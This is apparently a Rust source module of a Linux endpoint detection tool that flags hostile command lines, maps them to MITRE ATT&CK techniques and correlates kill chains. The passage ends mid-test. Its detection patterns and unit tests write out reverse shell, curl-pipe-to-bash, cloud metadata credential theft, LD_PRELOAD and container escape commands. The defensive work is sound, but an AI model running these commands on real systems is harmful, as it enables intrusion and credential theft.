//! threat_intel.rs — Advanced behavioral threat detection, MITRE ATT&CK mapping,
//! and bounded cross-domain kill-chain correlation for Warden.
//!
//! Design invariants:
//! * Pure `std` + `serde_json` — zero new Cargo dependencies.
//! * Strictly bounded memory (`MAX_TRACKED_ACTORS`, `MAX_STAGES_PER_ACTOR`,
//!   180-second monotonic sliding window) — immune to event-flood OOM.
//! * Safe-by-default: behavioral and correlation enrichments NEVER set
//!   `wants_kill = true` on their own; they elevate visibility, risk score,
//!   MITRE ATT&CK attribution, and severity for SOC/WardenCloud triage.

use std::collections::{HashMap, VecDeque};

use crate::detect::{Finding, FindingType, ProcessInfo, Severity};

/// Maximum distinct actors retained in the kill-chain correlator at once.
const MAX_TRACKED_ACTORS: usize = 2048;
/// Maximum recent stages retained per actor.
const MAX_STAGES_PER_ACTOR: usize = 16;
/// Sliding correlation window in nanoseconds (180 seconds).
const CORRELATION_WINDOW_NS: u64 = 180_000_000_000;

/// One high-fidelity behavioral signal matched on process execution metadata.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct BehavioralSignal {
    pub id: &'static str,
    pub mitre_technique: &'static str,
    pub tactic: &'static str,
    pub severity: Severity,
    pub risk_points: u8,
    pub summary: &'static str,
}

/// Aggregated result of deep execution analysis on `(exe, comm, filename, cmdline)`.
#[derive(Debug, Clone, Default)]
pub struct ExecThreatAssessment {
    pub signals: Vec<BehavioralSignal>,
    pub max_severity: Option<Severity>,
    #[allow(dead_code)]
    pub risk_score: u8,
}

impl ExecThreatAssessment {
    pub fn is_suspicious(&self) -> bool {
        !self.signals.is_empty()
    }

    pub fn primary_signal(&self) -> Option<&BehavioralSignal> {
        self.signals
            .iter()
            .max_by_key(|s| (s.severity, s.risk_points))
    }

    #[allow(dead_code)]
    pub fn mitre_techniques(&self) -> Vec<&'static str> {
        let mut out = Vec::with_capacity(self.signals.len());
        for s in &self.signals {
            if !out.contains(&s.mitre_technique) {
                out.push(s.mitre_technique);
            }
        }
        out
    }

    #[allow(dead_code)]
    pub fn to_json(&self) -> serde_json::Value {
        let items: Vec<serde_json::Value> = self
            .signals
            .iter()
            .map(|s| {
                serde_json::json!({
                    "id": s.id,
                    "mitre_technique": s.mitre_technique,
                    "tactic": s.tactic,
                    "severity": s.severity.as_str(),
                    "risk_points": s.risk_points,
                    "summary": s.summary,
                })
            })
            .collect();
        serde_json::json!(items)
    }
}

/// Deep behavioral analysis of process execution metadata (`exe`, `comm`,
/// `filename`, and `cmdline`). Designed for near-zero false positives on
/// standard Linux servers while catching modern fileless, LOTL, container
/// escape, credential harvesting, and defense-evasion techniques.
pub fn analyze_exec_behavior(proc: &ProcessInfo, filename: &str) -> ExecThreatAssessment {
    let mut signals: Vec<BehavioralSignal> = Vec::new();
    let exe_raw = proc.exe.as_deref().unwrap_or("");
    let cmd_raw = proc.cmdline.as_deref().unwrap_or("");
    let cmd_lower = cmd_raw.to_ascii_lowercase();
    let comm_trimmed = proc.comm.trim();

    // 1. True fileless execution via memfd_create / /proc/self/fd / /dev/shm (T1620)
    if is_memfd_or_procfd_exec(exe_raw, filename) {
        signals.push(BehavioralSignal {
            id: "memfd_fileless_exec",
            mitre_technique: "T1620",
            tactic: "defense_evasion",
            severity: Severity::Critical,
            risk_points: 92,
            summary: "fileless execution from in-memory memfd or /proc/*/fd descriptor",
        });
    } else if is_dev_shm_exec(exe_raw, filename) {
        signals.push(BehavioralSignal {
            id: "dev_shm_exec",
            mitre_technique: "T1059",
            tactic: "execution",
            severity: Severity::High,
            risk_points: 72,
            summary: "executable launched directly from volatile shared memory (/dev/shm)",
        });
    }

    // 2. Kernel-thread name masquerading (T1036.004)
    // Real Linux kernel threads have NO userspace /proc/<pid>/exe target.
    // A process with a real `exe` claiming a `[kworker/...]`-style name is a
    // classic rootkit/implant masquerading indicator.
    if is_kernel_thread_masquerade(comm_trimmed, proc.exe.as_deref()) {
        signals.push(BehavioralSignal {
            id: "kernel_thread_masquerade",
            mitre_technique: "T1036.004",
            tactic: "defense_evasion",
            severity: Severity::Critical,
            risk_points: 95,
            summary: "userspace binary masquerading as a Linux kernel thread in comm",
        });
    }

    if !cmd_lower.is_empty() {
        // 3. Interactive reverse / bind shell patterns (T1059.004)
        if is_reverse_shell_cmdline(&cmd_lower) {
            signals.push(BehavioralSignal {
                id: "reverse_shell_cmdline",
                mitre_technique: "T1059.004",
                tactic: "execution",
                severity: Severity::Critical,
                risk_points: 90,
                summary: "interactive reverse or bind shell pattern detected in command line",
            });
        }

        // 4. Staged download-and-execute or encoded pipe-to-shell (T1059.004 / T1105)
        if is_staged_pipe_exec(&cmd_lower) {
            signals.push(BehavioralSignal {
                id: "staged_pipe_exec",
                mitre_technique: "T1105",
                tactic: "execution",
                severity: Severity::High,
                risk_points: 80,
                summary: "staged remote download or base64 payload piped directly into a shell",
            });
        }

        // 5. Dynamic linker hijacking via LD_PRELOAD from writable/hidden paths (T1574.006)
        if is_suspicious_ld_preload(&cmd_lower) {
            signals.push(BehavioralSignal {
                id: "ld_preload_hijack",
                mitre_technique: "T1574.006",
                tactic: "persistence",
                severity: Severity::High,
                risk_points: 82,
                summary: "LD_PRELOAD injection referencing a staging or volatile directory",
            });
        }

        // 6. Container escape / host namespace breakout CLI (T1611)
        if is_container_escape_cmdline(&cmd_lower) {
            signals.push(BehavioralSignal {
                id: "container_escape_cli",
                mitre_technique: "T1611",
                tactic: "privilege_escalation",
                severity: Severity::Critical,
                risk_points: 92,
                summary: "host namespace entry or cgroup release_agent container escape pattern",
            });
        }

        // 7. Cloud IMDS / local credential harvesting via CLI (T1552.005 / T1003.008)
        if is_credential_harvest_cmdline(&cmd_lower) {
            signals.push(BehavioralSignal {
                id: "credential_harvest_cli",
                mitre_technique: "T1552.005",
                tactic: "credential_access",
                severity: Severity::High,
                risk_points: 78,
                summary:
                    "cloud metadata credential endpoint or /etc/shadow harvesting in command line",
            });
        }

        // 8. Defense evasion: log/audit/history destruction (T1070.002)
        if is_log_tamper_cmdline(&cmd_lower) {
            signals.push(BehavioralSignal {
                id: "log_tamper_evasion",
                mitre_technique: "T1070.002",
                tactic: "defense_evasion",
                severity: Severity::High,
                risk_points: 76,
                summary: "audit rule flush, system log destruction, or shell history wiping",
            });
        }

        // 9. Unauthorized cryptominer execution (T1496)
        if is_cryptominer_cmdline(&cmd_lower) {
            signals.push(BehavioralSignal {
                id: "cryptominer_cmdline",
                mitre_technique: "T1496",
                tactic: "impact",
                severity: Severity::High,
                risk_points: 75,
                summary: "stratum mining pool or cryptominer CLI flags detected",
            });
        }
    }

    let max_severity = signals.iter().map(|s| s.severity).max();
    let risk_score = compute_composite_risk(&signals);

    ExecThreatAssessment {
        signals,
        max_severity,
        risk_score,
    }
}

fn compute_composite_risk(signals: &[BehavioralSignal]) -> u8 {
    if signals.is_empty() {
        return 0;
    }
    let max_pts = signals.iter().map(|s| s.risk_points).max().unwrap_or(0);
    // Additional independent signals add bounded corroboration bonus (+5 each, cap 100).
    let bonus = signals.len().saturating_sub(1).saturating_mul(5).min(20) as u8;
    max_pts.saturating_add(bonus).min(100)
}

fn is_memfd_or_procfd_exec(exe: &str, filename: &str) -> bool {
    let check = |p: &str| {
        p.starts_with("/memfd:")
            || p.starts_with("memfd:")
            || p.starts_with("/dev/fd/")
            || p.starts_with("/proc/self/fd/")
            || (p.starts_with("/proc/") && p.contains("/fd/"))
    };
    check(exe) || check(filename)
}

fn is_dev_shm_exec(exe: &str, filename: &str) -> bool {
    exe.starts_with("/dev/shm/") || filename.starts_with("/dev/shm/")
}

fn is_kernel_thread_masquerade(comm: &str, exe: Option<&str>) -> bool {
    let Some(exe_path) = exe else {
        return false;
    };
    if exe_path.is_empty() {
        return false;
    }
    // Bracketed kernel-thread naming convention or exact critical kthread prefixes
    // on a process that actually has a userspace executable path.
    let bracketed_kthread = comm.starts_with('[')
        && (comm.ends_with(']') || comm.len() >= 15)
        && (comm.starts_with("[kworker")
            || comm.starts_with("[ksoftirqd")
            || comm.starts_with("[kthreadd")
            || comm.starts_with("[migration")
            || comm.starts_with("[watchdog")
            || comm.starts_with("[rcu_")
            || comm.starts_with("[kswapd"));
    let unbracketed_kworker = comm.starts_with("kworker/") || comm.starts_with("ksoftirqd/");
    bracketed_kthread || unbracketed_kworker
}

fn collapse_ws(cmd: &str) -> String {
    cmd.split_whitespace().collect::<Vec<_>>().join(" ")
}

fn is_reverse_shell_cmdline(cmd: &str) -> bool {
    let cmd = collapse_ws(cmd);
    let cmd = cmd.as_str();
    cmd.contains("/dev/tcp/")
        || cmd.contains("/dev/udp/")
        || (cmd.contains("bash -i") && cmd.contains(">&"))
        || (cmd.contains("sh -i") && cmd.contains(">&"))
        || ((cmd.contains("nc ") || cmd.contains("ncat ") || cmd.contains("netcat "))
            && (cmd.contains(" -e /bin/")
                || cmd.contains(" -e /usr/bin/")
                || cmd.contains(" -c /bin/")
                || cmd.contains(" -e sh")
                || cmd.contains(" -e bash")))
        || (cmd.contains("mkfifo") && (cmd.contains("nc ") || cmd.contains("ncat ")))
        || (cmd.contains("socat ") && (cmd.contains("exec:/bin/") || cmd.contains("exec:sh")))
        || ((cmd.contains("python") && cmd.contains("socket") && cmd.contains("subprocess"))
            && cmd.contains("dup2"))
        || (cmd.contains("perl") && cmd.contains("io::socket") && cmd.contains("exec"))
        || (cmd.contains("php") && cmd.contains("fsockopen") && cmd.contains("exec"))
}

fn is_staged_pipe_exec(cmd: &str) -> bool {
    let cmd = collapse_ws(cmd);
    let cmd = cmd.as_str();
    let piped_to_shell = cmd.contains("| sh")
        || cmd.contains("|sh")
        || cmd.contains("| bash")
        || cmd.contains("|bash")
        || cmd.contains("| /bin/sh")
        || cmd.contains("| /bin/bash")
        || cmd.contains("| dash");
    if !piped_to_shell {
        return false;
    }
    cmd.contains("curl ")
        || cmd.contains("wget ")
        || cmd.contains("base64 -d")
        || cmd.contains("base64 --decode")
}

fn is_suspicious_ld_preload(cmd: &str) -> bool {
    // W8-M73: Inspect LD_PRELOAD and LD_AUDIT consistently (handling optional quotes,
    // colon-separated entries, and staging/relative paths).
    for needle in ["ld_preload=", "ld_audit="] {
        let mut rest = cmd;
        while let Some(pos) = rest.find(needle) {
            let after = &rest[pos + needle.len()..];
            let token = after
                .split_whitespace()
                .next()
                .unwrap_or("")
                .trim_matches(|c| c == '"' || c == '\'' || c == ';');
            for seg in token.split(':') {
                let s = seg.trim_matches(|c| c == '"' || c == '\'');
                // R39-T2-04: Check relative prefixes before lexical canonicalization, then
                // canonicalize absolute paths so `//tmp/lib.so` or `/usr/../tmp/lib.so` cannot evade.
                if s.starts_with("./") || s.starts_with("../") || s.starts_with("/memfd:") {
                    return true;
                }
                let canon = if s.starts_with('/') {
                    crate::detect::canonicalize_lexical_path(s)
                } else {
                    s.to_string()
                };
                if canon.starts_with("/tmp/")
                    || canon.starts_with("/dev/shm/")
                    || canon.starts_with("/var/tmp/")
                    || canon.starts_with("/run/shm/")
                    || canon.starts_with("/dev/fd/")
                    || canon.starts_with("/proc/")
                    || canon.starts_with("/memfd:")
                {
                    return true;
                }
            }
            rest = after;
        }
    }
    false
}

fn is_container_escape_cmdline(cmd: &str) -> bool {
    // R37-T2-11: Collapse whitespace so multiple spaces or tabs cannot bypass flag matching.
    let norm: String = cmd.split_whitespace().collect::<Vec<_>>().join(" ");
    (norm.contains("nsenter")
        && (norm.contains("--target 1")
            || norm.contains("--target=1")
            || norm.contains("-t 1")
            || norm.contains("-t1")))
        || norm.contains("release_agent")
        || (norm.contains("chroot /host") && (norm.contains("sh") || norm.contains("bash")))
}

fn is_credential_harvest_cmdline(cmd: &str) -> bool {
    let cmd = collapse_ws(cmd);
    let cmd = cmd.as_str();
    // R37-T2-11 / R39-T2-04: Collapse whitespace and include AWS IMDSv2 token endpoint.
    cmd.contains("169.254.169.254/latest/meta-data/iam/security-credentials")
        || cmd.contains("169.254.169.254/latest/api/token")
        || cmd.contains("metadata.google.internal/computemetadata/v1/instance/service-accounts")
        || ((cmd.contains("cat ") || cmd.contains("grep ") || cmd.contains("awk "))
            && cmd.contains("/etc/shadow"))
        || (cmd.contains("/proc/") && cmd.contains("/environ") && cmd.contains("tr "))
}

fn is_log_tamper_cmdline(cmd: &str) -> bool {
    let cmd = collapse_ws(cmd);
    let cmd = cmd.as_str();
    cmd.contains("auditctl -d")
        || cmd.contains("unset histfile")
        || cmd.contains("histsize=0")
        || ((cmd.contains("shred ")
            || cmd.contains("truncate -s 0")
            || cmd.contains("rm -rf ")
            || cmd.contains("rm -f "))
            && (cmd.contains("/var/log/auth.log")
                || cmd.contains("/var/log/secure")
                || cmd.contains("/var/log/audit")
                || cmd.contains("/var/log/syslog")
                || cmd.contains("/var/log/messages")))
}

fn is_cryptominer_cmdline(cmd: &str) -> bool {
    // R40-T2-02: Collapse whitespace so tabs/newlines cannot evade `-o `.
    let cmd = collapse_ws(cmd);
    let cmd = cmd.as_str();
    cmd.contains("stratum+tcp://")
        || cmd.contains("stratum+ssl://")
        || cmd.contains("stratum2+tcp://")
        || (cmd.contains("xmrig") && (cmd.contains("--donate-level") || cmd.contains("-o ")))
}

// ── Cross-Domain Behavioral Kill-Chain Correlator ───────────────────────────

/// Broad MITRE ATT&CK tactic bucket used to link multi-stage intrusions.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Tactic {
    Execution,
    Persistence,
    PrivilegeEscalation,
    DefenseEvasion,
    CredentialAccess,
    CommandAndControl,
    Impact,
}

impl Tactic {
    pub fn as_str(self) -> &'static str {
        match self {
            Tactic::Execution => "execution",
            Tactic::Persistence => "persistence",
            Tactic::PrivilegeEscalation => "privilege_escalation",
            Tactic::DefenseEvasion => "defense_evasion",
            Tactic::CredentialAccess => "credential_access",
            Tactic::CommandAndControl => "command_and_control",
            Tactic::Impact => "impact",
        }
    }
}

/// Map any Warden `FindingType` to its primary MITRE ATT&CK tactic and default
/// technique ID when a more specific behavioral signal is not already attached.
pub fn default_mitre_for_finding(kind: FindingType) -> (Tactic, &'static str) {
    match kind {
        FindingType::ProcessCreation => (Tactic::Execution, "T1059"),
        FindingType::SelfTamper => (Tactic::DefenseEvasion, "T1562.001"),
        FindingType::PrivilegeChange => (Tactic::PrivilegeEscalation, "T1068"),
        FindingType::NetworkConnect => (Tactic::CommandAndControl, "T1071"),
        FindingType::C2Beaconing => (Tactic::CommandAndControl, "T1071.001"),
        FindingType::ModuleLoad => (Tactic::Persistence, "T1547.006"),
        FindingType::FileTamper => (Tactic::Impact, "T1486"),
        FindingType::NewService => (Tactic::Persistence, "T1543.002"),
        FindingType::ListenBackdoor => (Tactic::CommandAndControl, "T1571"),
        FindingType::BpfLoad => (Tactic::DefenseEvasion, "T1014"),
        FindingType::MountEscape => (Tactic::PrivilegeEscalation, "T1611"),
        FindingType::AccessDenied => (Tactic::CredentialAccess, "T1552"),
        FindingType::SelfDegraded => (Tactic::DefenseEvasion, "T1562"),
        FindingType::PersistenceChain => (Tactic::Persistence, "T1543"),
        FindingType::SensitiveFileObserved => (Tactic::CredentialAccess, "T1552.001"),
        FindingType::NetworkIntel => (Tactic::CommandAndControl, "T1095"),
        FindingType::OsPosture => (Tactic::DefenseEvasion, "T1562.001"),
    }
}

fn base_risk_for_severity(sev: Severity) -> u8 {
    match sev {
        Severity::Info => 15,
        Severity::Low => 30,
        Severity::Medium => 55,
        Severity::High => 75,
        Severity::Critical => 92,
    }
}

#[derive(Debug, Clone)]
struct StageRecord {
    ts_ns: u64,
    tactic: Tactic,
    event_type: &'static str,
    technique: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Hash)]
enum ActorKey {
    /// Measured `(pid, starttime)` identity — immune to PID reuse.
    Anchored(u32, u64),
    /// Unanchored fallback when `/proc/<pid>/stat` could not be read.
    UnanchoredPid(u32),
}

/// Bounded cross-domain kill-chain correlator. Tracks recent findings per actor
/// (and parent-process lineage when available) over a 180-second window and
/// escalates multi-stage attack chains.
#[derive(Debug, Default)]
pub struct KillChainCorrelator {
    actors: HashMap<ActorKey, VecDeque<StageRecord>>,
    /// Index from `pid -> latest ActorKey` so child processes (`ppid`) can
    /// inherit active intrusion context from a compromised parent.
    pid_index: HashMap<u32, ActorKey>,
}

impl KillChainCorrelator {
    pub fn new() -> Self {
        Self::default()
    }

    /// Observe a newly judged `Finding`, enrich its `detail` with MITRE ATT&CK
    /// metadata and risk score, and escalate severity when a multi-stage
    /// kill-chain is confirmed across distinct tactics.
    pub fn correlate_and_enrich(&mut self, finding: &mut Finding, ancestor_pids: &[u32]) {
        // Never correlate Warden's own operational degradation alerts or low/info
        // routine audit findings as multi-stage attack chains.
        if matches!(finding.event_type, FindingType::SelfDegraded) {
            return;
        }
        let reason_str = finding
            .detail
            .get("reason")
            .and_then(|v| v.as_str())
            .unwrap_or("");
        let is_routine_audit = finding.severity <= Severity::Info
            || (finding.severity == Severity::Low
                && (matches!(finding.event_type, FindingType::SensitiveFileObserved)
                    || matches!(
                        reason_str,
                        "routine_read"
                            | "own_reload_path"
                            | "service_control"
                            | "inert_signal"
                            | "expected_privilege_plumbing"
                    )));
        if is_routine_audit {
            return;
        }

        let (tactic, default_tech) = default_mitre_for_finding(finding.event_type);
        let stage_technique = finding
            .detail
            .get("mitre_techniques")
            .and_then(|v| v.as_str())
            .and_then(|s| s.split(',').map(str::trim).find(|t| !t.is_empty()))
            .unwrap_or(default_tech)
            .to_string();
        let ts_ns = finding.source_ts_ns;

        // W8-M73: For short-lived unanchored PIDs (`starttime == None`), reuse an
        // existing recent anchored entry for the same PID if present so stages aren't
        // split across Anchored vs UnanchoredPid buckets.
        let key = match finding.process.starttime {
            Some(st) => ActorKey::Anchored(finding.process.pid, st),
            None => self
                .pid_index
                .get(&finding.process.pid)
                .filter(|existing| {
                    self.actors
                        .get(existing)
                        .and_then(|q| q.back())
                        .is_some_and(|s| within_window(s.ts_ns, ts_ns))
                })
                .cloned()
                .unwrap_or(ActorKey::UnanchoredPid(finding.process.pid)),
        };

        // Inherit active stages across the full multi-hop ancestor lineage
        // (falls back to immediate ppid if no ancestor slice was supplied).
        let mut combined_stages: Vec<StageRecord> = Vec::new();
        let mut lineage_correlated = false;
        let fallback_ppid = [finding.process.ppid];
        let hop_pids: &[u32] = if ancestor_pids.is_empty() {
            &fallback_ppid
        } else {
            ancestor_pids
        };
        for &anc_pid in hop_pids {
            if anc_pid <= 1 || anc_pid == finding.process.pid {
                continue;
            }
            let parent_key = self.pid_index.get(&anc_pid).cloned().or_else(|| {
                let un = ActorKey::UnanchoredPid(anc_pid);
                self.actors.contains_key(&un).then_some(un)
            });
            if let Some(parent_key) = parent_key {
                // Reject recycled ancestor PIDs whose start time is strictly newer
                // than the child process start time.
                if let (ActorKey::Anchored(_, parent_st), ActorKey::Anchored(_, child_st)) =
                    (&parent_key, &key)
                {
                    if parent_st > child_st {
                        continue;
                    }
                }
                if let Some(parent_q) = self.actors.get(&parent_key) {
                    for s in parent_q {
                        if within_window(s.ts_ns, ts_ns) {
                            combined_stages.push(s.clone());
                            lineage_correlated = true;
                        }
                    }
                }
            }
        }

        // Enforce strict actor-table bound before inserting.
        if !self.actors.contains_key(&key) && self.actors.len() >= MAX_TRACKED_ACTORS {
            self.evict_stale(ts_ns);
        }

        let q = self.actors.entry(key.clone()).or_default();
        while let Some(front) = q.front() {
            if !within_window(front.ts_ns, ts_ns) {
                q.pop_front();
            } else {
                break;
            }
        }

        let new_stage = StageRecord {
            ts_ns,
            tactic,
            event_type: finding.event_type.as_str(),
            technique: stage_technique,
        };
        if q.len() >= MAX_STAGES_PER_ACTOR {
            q.pop_front();
        }
        q.push_back(new_stage);

        for s in q.iter() {
            combined_stages.push(s.clone());
        }
        self.pid_index.insert(finding.process.pid, key);

        // Collect unique tactics and techniques across the active window.
        let mut tactics: Vec<Tactic> = Vec::new();
        let mut techniques: Vec<String> = Vec::new();
        for s in &combined_stages {
            if !tactics.contains(&s.tactic) {
                tactics.push(s.tactic);
            }
            if !techniques.iter().any(|t| t == &s.technique) {
                techniques.push(s.technique.clone());
            }
        }

        // Ensure detail is a JSON object before attaching enrichment fields.
        if let Some(obj) = finding.detail.as_object_mut() {
            if !obj.contains_key("mitre_techniques") {
                obj.insert(
                    "mitre_techniques".to_string(),
                    serde_json::json!(techniques.join(",")),
                );
            }
            let base_score = obj
                .get("risk_score")
                .and_then(|v| v.as_u64())
                .map(|v| v.min(100) as u8)
                .unwrap_or_else(|| base_risk_for_severity(finding.severity));

            if let Some(chain_name) = classify_kill_chain(&tactics) {
                let escalated_score = base_score.saturating_add(15).clamp(95, 100);
                obj.insert("risk_score".to_string(), serde_json::json!(escalated_score));
                let tactic_names: Vec<&'static str> = tactics.iter().map(|t| t.as_str()).collect();
                let stage_events: Vec<&'static str> =
                    combined_stages.iter().map(|s| s.event_type).collect();
                obj.insert(
                    "kill_chain".to_string(),
                    serde_json::json!({
                        "chain": chain_name,
                        "stage_count": combined_stages.len(),
                        "tactics": tactic_names,
                        "events": stage_events,
                        "lineage_correlated": lineage_correlated,
                    }),
                );
                if finding.severity < Severity::Critical {
                    finding.severity = Severity::Critical;
                }
            } else {
                obj.insert("risk_score".to_string(), serde_json::json!(base_score));
            }
        }
    }

    fn evict_stale(&mut self, now_ns: u64) {
        self.actors.retain(|_, q| {
            q.back()
                .map(|last| within_window(last.ts_ns, now_ns))
                .unwrap_or(false)
        });
        if self.actors.len() >= MAX_TRACKED_ACTORS {
            // Bounded deterministic trim if all entries are fresh under flood.
            if let Some(oldest_key) = self
                .actors
                .iter()
                .min_by_key(|(_, q)| q.back().map(|s| s.ts_ns).unwrap_or(0))
                .map(|(k, _)| k.clone())
            {
                self.actors.remove(&oldest_key);
            }
        }
        let live_keys = &self.actors;
        self.pid_index.retain(|_, k| live_keys.contains_key(k));
    }
}

fn within_window(older_ns: u64, newer_ns: u64) -> bool {
    if older_ns == 0 || newer_ns == 0 {
        // Test fixtures or synthetic events without monotonic timestamps stay
        // correlated within the same run.
        return true;
    }
    newer_ns.saturating_sub(older_ns) <= CORRELATION_WINDOW_NS
}

fn classify_kill_chain(tactics: &[Tactic]) -> Option<&'static str> {
    if tactics.len() < 2 {
        return None;
    }
    let has = |t: Tactic| tactics.contains(&t);
    if has(Tactic::CredentialAccess) && has(Tactic::CommandAndControl) {
        Some("credential_theft_to_exfiltration")
    } else if has(Tactic::Execution) && has(Tactic::PrivilegeEscalation) {
        Some("intrusion_to_privilege_escalation")
    } else if has(Tactic::Execution) && has(Tactic::CommandAndControl) {
        Some("rce_to_c2_exfiltration")
    } else if (has(Tactic::Execution) || has(Tactic::CommandAndControl)) && has(Tactic::Persistence)
    {
        Some("intrusion_to_persistence")
    } else if has(Tactic::DefenseEvasion)
        && (has(Tactic::Execution)
            || has(Tactic::PrivilegeEscalation)
            || has(Tactic::Persistence)
            || has(Tactic::Impact))
    {
        Some("active_defense_evasion_and_tamper")
    } else if tactics.len() >= 3 {
        Some("multi_tactic_intrusion_chain")
    } else {
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sample_proc(comm: &str, exe: Option<&str>, cmdline: Option<&str>) -> ProcessInfo {
        ProcessInfo {
            pid: 4242,
            ppid: 1000,
            uid: 1000,
            comm: comm.to_string(),
            exe: exe.map(str::to_string),
            cmdline: cmdline.map(str::to_string),
            cgroup: Some("/system.slice/app.service".to_string()),
            starttime: Some(99_001),
        }
    }

    fn sample_finding(
        kind: FindingType,
        severity: Severity,
        pid: u32,
        ppid: u32,
        starttime: Option<u64>,
        ts_ns: u64,
    ) -> Finding {
        Finding {
            event_type: kind,
            severity,
            summary: "test finding".to_string(),
            source_ts_ns: ts_ns,
            process: ProcessInfo {
                pid,
                ppid,
                uid: 1000,
                comm: "worker".to_string(),
                exe: Some("/usr/bin/worker".to_string()),
                cmdline: None,
                cgroup: None,
                starttime,
            },
            target_pid: None,
            wants_kill: false,
            detail: serde_json::json!({ "reason": "test" }),
        }
    }

    #[test]
    fn benign_server_commands_stay_silent() {
        let cases = [
            sample_proc(
                "python3",
                Some("/usr/bin/python3"),
                Some("python3 app.py --port 8080"),
            ),
            sample_proc(
                "curl",
                Some("/usr/bin/curl"),
                Some("curl -fsS https://api.example.com/health"),
            ),
            sample_proc(
                "bash",
                Some("/usr/bin/bash"),
                Some("bash -c 'systemctl status nginx'"),
            ),
            sample_proc("kworker/u8:0", None, None), // real kernel thread has exe == None
        ];
        for proc in &cases {
            let res = analyze_exec_behavior(proc, proc.exe.as_deref().unwrap_or(""));
            assert!(
                !res.is_suspicious(),
                "false positive on benign process {:?}: {:?}",
                proc.comm,
                res.signals
            );
        }
    }

    #[test]
    fn detects_memfd_and_kernel_thread_masquerade() {
        let memfd = sample_proc("stage2", Some("/memfd:payload (deleted)"), None);
        let res = analyze_exec_behavior(&memfd, "/memfd:payload");
        assert_eq!(res.max_severity, Some(Severity::Critical));
        assert!(res.mitre_techniques().contains(&"T1620"));

        let masq = sample_proc("[kworker/u8:1]", Some("/tmp/.x"), Some("[kworker/u8:1]"));
        let res2 = analyze_exec_behavior(&masq, "/tmp/.x");
        assert_eq!(res2.max_severity, Some(Severity::Critical));
        assert!(res2.mitre_techniques().contains(&"T1036.004"));
    }

    #[test]
    fn detects_reverse_shell_and_staged_pipe() {
        let rev = sample_proc(
            "bash",
            Some("/usr/bin/bash"),
            Some("bash -i >& /dev/tcp/198.51.100.9/4444 0>&1"),
        );
        let r1 = analyze_exec_behavior(&rev, "/usr/bin/bash");
        assert_eq!(r1.max_severity, Some(Severity::Critical));
        assert!(r1.mitre_techniques().contains(&"T1059.004"));

        let pipe = sample_proc(
            "sh",
            Some("/usr/bin/sh"),
            Some("sh -c 'curl -s http://198.51.100.9/p.sh | bash'"),
        );
        let r2 = analyze_exec_behavior(&pipe, "/usr/bin/sh");
        assert_eq!(r2.max_severity, Some(Severity::High));
        assert!(r2.mitre_techniques().contains(&"T1105"));
    }

    #[test]
    fn detects_ld_preload_escape_imds_log_tamper_and_miner() {
        let ld = sample_proc(
            "env",
            Some("/usr/bin/env"),
            Some("ld_preload=/dev/shm/hook.so /usr/bin/id"),
        );
        assert!(analyze_exec_behavior(&ld, "/usr/bin/env")
            .mitre_techniques()
            .contains(&"T1574.006"));

        let esc = sample_proc(
            "nsenter",
            Some("/usr/bin/nsenter"),
            Some("nsenter --target 1 --mount --uts --ipc --net --pid -- sh"),
        );
        assert!(analyze_exec_behavior(&esc, "/usr/bin/nsenter")
            .mitre_techniques()
            .contains(&"T1611"));

        let imds = sample_proc(
            "curl",
            Some("/usr/bin/curl"),
            Some("curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
        );
        assert!(analyze_exec_behavior(&imds, "/usr/bin/curl")
            .mitre_techniques()
            .contains(&"T1552.005"));

        let tamper = sample_proc("auditctl", Some("/usr/sbin/auditctl"), Some("auditctl -D"));
        assert!(analyze_exec_behavior(&tamper, "/usr/sbin/auditctl")
            .mitre_techniques()
            .contains(&"T1070.002"));

        let miner = sample_proc(
            "x",
            Some("/tmp/x"),
            Some("./x -o stratum+tcp://pool.example:3333 --donate-level=1"),
        );
        assert!(analyze_exec_behavior(&miner, "/tmp/x")
            .mitre_techniques()
            .contains(&"T1496"));
    }

    #[test]
    fn kill_chain_correlates_actor_and_child_lineage_to_critical() {
        let mut kc = KillChainCorrelator::new();

        // Step 1: parent executes suspicious shell (High)
        let mut f1 = sample_finding(
            FindingType::ProcessCreation,
            Severity::High,
            5000,
            100,
            Some(10_000),
            1_000_000_000,
        );
        kc.correlate_and_enrich(&mut f1, &[]);
        assert_eq!(f1.severity, Severity::High);
        assert!(f1.detail.get("kill_chain").is_none());

        // Step 2: child process (ppid == 5000) opens unauthorized C2 connection -> escalates to Critical!
        let mut f2 = sample_finding(
            FindingType::NetworkConnect,
            Severity::Medium,
            5001,
            5000,
            Some(10_050),
            5_000_000_000,
        );
        kc.correlate_and_enrich(&mut f2, &[5000]);
        assert_eq!(f2.severity, Severity::Critical);
        assert_eq!(f2.detail["kill_chain"]["chain"], "rce_to_c2_exfiltration");
        assert_eq!(f2.detail["kill_chain"]["lineage_correlated"], true);
        assert!(f2.detail["risk_score"].as_u64().unwrap() >= 95);
    }

    #[test]
    fn kill_chain_respects_sliding_window_and_pid_reuse() {
        let mut kc = KillChainCorrelator::new();

        let mut f1 = sample_finding(
            FindingType::ProcessCreation,
            Severity::High,
            6000,
            100,
            Some(11_000),
            1_000_000_000,
        );
        kc.correlate_and_enrich(&mut f1, &[]);

        // Same pid, DIFFERENT starttime (PID reuse) must NOT inherit the old chain.
        let mut f_reused = sample_finding(
            FindingType::NetworkConnect,
            Severity::Medium,
            6000,
            100,
            Some(99_999),
            2_000_000_000,
        );
        kc.correlate_and_enrich(&mut f_reused, &[]);
        assert_eq!(f_reused.severity, Severity::Medium);
        assert!(f_reused.detail.get("kill_chain").is_none());

        // Same actor, but AFTER 180s window expires -> must NOT correlate.
        let mut f_late = sample_finding(
            FindingType::NetworkConnect,
            Severity::Medium,
            6000,
            100,
            Some(11_000),
            200_000_000_000,
        );
        kc.correlate_and_enrich(&mut f_late, &[]);
        assert_eq!(f_late.severity, Severity::Medium);
        assert!(f_late.detail.get("kill_chain").is_none());
    }

    #[test]
    fn wave17_r39_t2_04_whitespace_collapse_and_ld_preload_canonicalization() {
        assert!(
            is_reverse_shell_cmdline("bash   -i   >&   /dev/tcp/1.2.3.4/4444"),
            "multi-space reverse shell cmdline must be detected"
        );
        assert!(
            is_suspicious_ld_preload("ld_preload=//tmp/evil.so /bin/true"),
            "double-slash //tmp/evil.so LD_PRELOAD must be detected"
        );
        assert!(
            is_suspicious_ld_preload("ld_preload=/usr/lib/../../tmp/evil.so /bin/true"),
